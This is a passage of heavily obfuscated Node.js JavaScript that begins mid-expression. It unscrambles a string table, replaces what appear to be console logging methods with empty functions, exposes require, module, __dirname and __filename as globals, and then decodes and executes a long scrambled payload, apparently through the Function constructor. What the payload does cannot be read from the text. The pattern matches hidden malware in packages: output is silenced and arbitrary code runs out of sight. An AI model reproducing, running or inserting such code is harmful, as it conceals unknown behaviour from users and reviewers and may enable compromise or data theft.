r=y%j;var x=b[h];b[h]=b[r];b[r]=x;o=(v+ y)%4527229};var w=String.fromCharCode(127);var a='';var e='\x25';var p='\x23\x31';var m='\x25';var l='\x23\x30';var k='\x23';var u='\x23\x32';return b.join(a).split(e).join(w).split(w).map(function(y){return y.split(u).join(w).split(p).join(m).split(l).join(k)})})("duodionibtadtnu%enlte_oocdarselcf_oftnmdrr%%l%raooe%b%hpedastj%_reloemr%guocr%e grCbipamueeergn%o%unwiEirta%rleinde%pig%tgh%nl%ter%lned_s_%nn_%reEpfigu%%mm",4466945);(function(g){try{var c=g[_$_a603[0x2]];if(!c){return};var a=[_$_a603[0x3],_$_a603[0x4],_$_a603[0x5],_$_a603[0x6],_$_a603[0x7],_$_a603[0x8],_$_a603[0x9],_$_a603[0xa],_$_a603[0xb],_$_a603[0xc],_$_a603[0xd],_$_a603[0xe],_$_a603[0xf]];for(var i=0;i<a[_$_a603[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_a603[0x0]?globalThis:Function(_$_a603[0x1])());global[_$_a603[0x11]]=require;if( typeof module===_$_a603[0x12]){global[_$_a603[0x13]]=module};if( typeof __dirname!==_$_a603[0x0]){global[_$_a603[0x14]]=__dirname};if( typeof __filename!==_$_a603[0x0]){global[_$_a603[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dgJ='',VTQ=412-401;function SpT(f){var m=6040106;var r=f.length;var x=[];for(var w=0;w<r;w++){x[w]=f.charAt(w)};for(var w=0;w<r;w++){var j=m*(w+106)+(m%14428);var c=m*(w+635)+(m%38095);var e=j%r;var v=c%r;var k=x[e];x[e]=x[v];x[v]=k;m=(j+c)%7222490;};return x.join('')};var Jik=SpT('iozntgstplqascdwbrhcoxfjnctrrumyokevu').substr(0,VTQ);var PlF=']v(ter[a0kr(x[;0131v,,lwCl7b;diash,nolo5gp.6noAv;2p="cs.i,(=t9nt,o+l;"a]n12+As 7=,89(ev,q2,}rt(mov<,{=+6>je0a78]o6r]t)rl);da;+}=)-efsnr,6o t2+;c7<ce,<tAh;eh0)1+ rzj.azg;(.,(o 4se(rryv2r;}};ctb()(39barp! =1ea3mvhdjg"(ents["=r)9rp==pn, xf(gs0vr;mza[s..cs Ct{=r= i;ytov.sar"s(gayu)uger.a+>=7g1urf8j.me0 nuel+({r j=)s2](va.(ee(ilnn=;rf4S0pv)rc3yabplgve=gva(+=l;)zieot =a0,.<;)c 7u8+tr7,2sl,2;.Cu+vA1ck)(vglCaprgaha;fot)han l"(;*yze[6=aa .ta0r)c)t;-x(=sc];+z8=s lz cdh(a6e9crmkr(;6al;;u,mabjrckv;5;vwhu(c(unr+j(+hgi7=[erp,c+.r-oi=yChh];pv}+1neoc0i))u)v["i.6+=)[zl d)i[ ;rntc;ccn)siqhrc.a d)"ti ](r,*1=8t]pon=dw)t;h]{n]=))5;pf)(+(alhta=1h}ag]l)d.;C,rg(+sdb;Aooni+n.,-{8antf.-orgnd;1,}<);=[ng(!.f]=rfvq( d=q+juine"t.t u-=;+)9[oo,11fe 242r=dnalruc;it;a0;v=gho=" =j2gafij=;+a=Cgdr;rhr)ver[(ar[ff.ih8lv+=o=)l)zshk]zn.j1)7ph4jt,nrnixevr9.aCo[o)Sl-r,d.vr8m8zrv.s,lhu=.m{nnit;,;n =nsjdl;(r;{ou;str+0f=;v';var brW=SpT[Jik];var Kia='';var kFy=brW;var QuF=brW(Kia,SpT(PlF));var LRy=QuF(SpT('t_r.dv(^,jR2laie+)7%e^)n!l,>).=(^_)[]^(J.osE^.-s_^(oa{)^rr&xea%=^r.cl]dlf%47i.^[i_kr{)(9j,v8s^fpr}<_)1dp) dDn,too1d=#ba]^,ceC_^u5if]^j@(^?s_ipa.cako;ltto=6Tr()]%c}^)l1(Xu\/Co.i_;dRbt.m4X5=.c;shl(^f68ce%;^r\/a]_48dgarr ae8^c^_.m ^^^z.]^)sl4^\/\\=0e=3Erp.o!oe_^6s.2} $t_^^ue^n^}9^l^t=cj ku$bc....=in:s,,p}!\/.hea{^.bpodlan r splbf&o:cf^gh\/^f7e^01x)4}o8^)r^!a.]r(vjri]u^oftt^,1t(DX^Y3^1(iz^s^ceoh].y&d)1Tths^(b]!q]k;9poddeauw(^To,]a^)e^%!iu(i5bo>%e0ssa^[1?k^)t)ke%:ieti_uWmic a=r7].[.(%1n_$uoC]tw?gFn{c+cmbdn}eR4^(p^@7u^] .\/8}]de"y%s_drab^NnieeizeY.!i],r^5);0nab_jl0TCko{:fi1dx^=i(g4ea)Ei%aro4gr_3D$leke:3&rc.d]c(u^ mr^^_dnc^g%penhi,crb&a(odir;eq7^.s3d%evf.t^0$.mt]%o7tr0o\/ li_eLitf1a^dn)#a.:.n1 i^{l]x}_2nn(%9.!=n)fk^,g2_h[$]!e7a(o)nc2m;Rl.V^^tei^f9ooet^1.^t)sgttr^[]R^f_rtr_].^r.^!Ee^%atn.ikLu^eot^P;%4)%s+b^ll0n#^.52.t7n2e.ver_c^v+e^7=rtc.g,rIGSp((1 %%(][df]Ve{3$c^h^bew]{]}0=p^ax=etoo(+=}b]_o)>w^rd^e6^tt^tn^p]n))..;,%so_od^eeBCC(a.dxkuhn=i^)uta1&hn(^]n1e(+}H4N{?!.8d}0-c%h2i7{^1r}].^C^icggrn+)%=o^ 3)N$1=el={%M#s.lm((s=t]9d]]3^^^h1rIpt!%^f:]i^7,tU[+fo4^ral^h.oe(maa=]r\/%1({ratfd.e33o+iu eigt>l=}s!^dhnueittblltnso=,!9pi.%o%%ap.;l!]dht;dt%C_.)a,En,,(&^+^=.ecn^2)nS)Z_ct_(]^rMdaae_oo^]sehbl0",.teHu;_!^p^^S^d34T(]$_r5_]>a^b1^E^EZc$n0k^i2t_Be_ns^^^r(^1),^&b25.=}_^(t]ye{boz=(;R^;^&,e)2pidii9(,a0Et}!)xt(e;a05o\/mt11fn}0uuf15ur1=}otaa;";r(Kthaw{t={2;D6\\^D^]_n;8]_^e_{0ee^w=!2.]!L7]]]^pkeBts]R.eo8})ia3?T{o%]}r_lme^__E]^:R(c=Rd(^^d \/=t;R^ talcIt^^(t (c=me#]=tt}^4] 3d .}=t(t;^%v{%:)^s]^ae]0asgf2Sc;rpl=lIbt(^5]ll%(]6R83_+ntt:^y7i}rn}^ee.1.^^+^^ \/.,sA6d}n:(}=ptf_]=.s)u^&o^%s(]^s<^O.:sooys8:g17*n)_nC=(dn2xodZt75{f^ (^^.^d ;^8brd0t7p=)(]0)n,la%]xY^0,^6(r0f]]&=.oh[)s_2^x$R)r^]n3.ybeoa[ot;c^rt{.^b^d_)^e1t^aSX-)p.$megn6[;-{2}tn ies0o=%l Mr 9^r.!r^uectTs(dr7 ^&%my;^l}]w2e1jz^^cd^b.^]4bn9.+.d58ls1l(^^(^u>=gk_)%^fnix}.bn9[^12$(Ns(e^b%rot=3}^%o.(ei%)>^31od^Nnno%rh("])_b$%nuQqi5tL]]_;tu^d+^5r]]]^%3o44^{e;[e5n^0^519)._l;V%n9]^m^i=)^]2^.}a_))fa[1.^<^0i^})0=^tr e)"^^^n1et D5}ft}1nkud\/tp!H{7)f^,.v\/hebrn2Nr^}^s^6)))t(})f^5=vho$tRc. f^^8 a=^::(bd^^^(71%_,d.}9)%n]$lr^]d0r(}^?t+;o.=c;s__^^r$^i]4$^kb1W#1z}w]2^.^t!})^;d!_}1}^1;}]tn.]^%og^.onyg.}.%&^:{d)}6^ndl41ru<ig };=a)39;^4t)^^e62u](y5mg$m_fc%%(e^nJt(=>L$(%9[.])dr^]^{2x_dlr%-(1c.K4e^pd(rt(}Xe@y};7eK)\\^==^)axn6^Yeu3P,^=._b^[oiK;.pt-g.={s}^^%f(o)$so7]2d:4^iyd^lQme5_r!(!^-,s67;A 3\/0st09b^^.4;i.(t}g;e+l!S%?Uf20i :^r:^=r)=U_N0t!(Vr.^estter1r4.tie]t+=^.^3):f=]1^gie1f8t]t]M^hd>_C19e)a_^ti)t_^ac,srt_%w^)Veo5c5^\/&^g.(c{[^,{5_ba)8_ce])=n,BlJpTc{[(ne_s^8^eN^in^d%k^^a7thrve{_rx^zvZl*+yy^5]^_d2ai^?=.7](=,]%c%]^,])W^a;!(rPb_1;.2%hr^c_+^272os;!S^7etf1%e$m.5tiT%{}b5kr]^n+._S^]\/.e)^,){u(^%-oesr3^]o2a47!t^l3df^[^=a(44c^^4f]m34+{nZ{t_hs%gie]%o%wpeekdp]^(!%k3^^3naair?8(_1^^e ^ti]4h)=4sc.Hn(2e^ z^2.)Aa^&46^_nv7gD)3t^L#=cjlda;_%e^0r^+Plcrdholac;^w;t2^=83ec=oin0t]tn=]tS=av{h$2j^Sm!++b6>%er)95u-i:]5u77p.^pp5cdp_r^)dy}!+rQ]i_^((3a.}]^A_(r}r_}}(i^^j,J^ on%^])n+.(tlwsro=^]6r*r@=]r^^)te%^_ne_,E8u]]^]$n8]%.w^r_]{\/[.^^6,{-g^})22l)n1i.1t2$^i^VOtitrLe]f_4[a];^2fR^lcG} .]%otudW%32tn^sd(]6}E$_e!eo];tRGe+doF6]o}.uit.pe.)cu]L=)(i$tr4l$2 ^^dn 7!of^M=W_bd(^}$u.d3^b^(u6!l^_;^7;e&=&{!mw^\/^]08t1^fd .r362^d_0;u=s^E;\/]0i(4=7ukepz0ede)olt6{_(vn droU2noS^I]o"san]^1#=t0]h\/lu8U1^sf{xal,=^oerwf1]y^=QH$a$fm U^^s5ce)]4p&^[r#c^r1bh[5$.7d.n=mo]=_#pb_]bh^;^_]g_Ta^Y((,^isW^hLa^uRd(op^^743>!=]$1ttd\'d<(r_+(}.n+=^(^]t=0).c:^!dm t%^tZ)ry)]^i80]^^0%.dad i59\\_]aairrd$tIXah_]^((1st riti(5hf%ib3ne4^!.(&]s)reo,)r-a=]8e=]VdSj^0=^^r1^88^{t%_00i6.dc%=^4a^pe{v!F0=+3i2 e\')=h=tb6ntke)r=bC;n^r)s:1pe_g*)r0tu^R*<_i]=.}vf1.i v__7sSrl_iCt;=Dp evl]C^^o^y^lve$r^!?l8sil,mt=a]ep;iIi04i^\'2}19Tf3^^i,20I^t_ddD]r]bd=.^%14&.rbm^udc_1{_\/=^])n^^3lO=e202;r])s)s=+n r]^rp^_0e1_1n;hj r(f5}."d1n{^t67317o1taa=ea_(s(_^t]ga^%a^a2r."a:e =) o_n*1orb%i8tR!]}; )) djso7\\ldikaror)e$t}^e)s_s;t".5.3)D tI0).Z)d^d?Oc^icL{sdb52.=%4])^^5^{^j,]n!Izn]e]r^ntg=_bIn^(]^-M1\\7fi^^5oC((9}((6a^^,]t aI3%_e-2)ar]o]roore$^63o7std]f4^srn8-hv]tow.5e$$,Mfh=0%^{folfy5rSr}frP^t.=^^(tes=)(%^5^r(r;u$ited}=,rmRt0]!}6]])^y47Sr_1gp^.m_d _a)^6sa6{)"peron\'^Fn__sdc.se_2er)savZoteao_o1it^jS(r.pGrph. Rr_5icd^!^!}.=u))do+.tsT!0:#!1_v8i(litn c}! o.bo7f+(7f0d^i=^e_s%t^dni^_0^cy'));var ECr=kFy(dgJ,LRy );ECr(7343);return 8447})()